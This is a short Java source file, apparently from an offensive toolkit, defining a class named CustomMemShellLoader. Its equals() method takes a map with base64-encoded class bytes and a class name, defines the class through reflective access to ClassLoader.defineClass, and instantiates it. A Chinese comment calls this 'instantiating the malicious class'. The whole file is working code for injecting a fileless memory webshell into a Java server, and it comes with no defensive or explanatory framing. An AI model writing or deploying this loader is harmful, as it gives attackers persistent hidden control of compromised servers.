import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.PrintStream;
import java.lang.reflect.Method;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.HashMap;

public class CustomMemShellLoader extends ClassLoader {

    public CustomMemShellLoader() {
    }

    public boolean equals(Object paramerMap) {

        try {
            HashMap map = (HashMap) paramerMap;

            byte[] bytes = (byte[]) map.get("base64Code");
            String base64Code = new String(bytes, StandardCharsets.UTF_8);

            byte[] name = (byte[]) map.get("className");
            String className = new String(name, StandardCharsets.UTF_8);

            byte[] classBytes = Base64.getDecoder().decode(base64Code);

            ClassLoader cl = ClassLoader.getSystemClassLoader();
            java.lang.reflect.Method defineClass = ClassLoader.class.getDeclaredMethod(
                    "defineClass", String.class, byte[].class, int.class, int.class
            );
            defineClass.setAccessible(true);
            Class<?> evilClass = (Class<?>) defineClass.invoke(cl, className, classBytes, 0, classBytes.length);

            // 实例化恶意类
            evilClass.newInstance();

            return true;
        } catch (Exception e) {
            return false;
        }
    }
}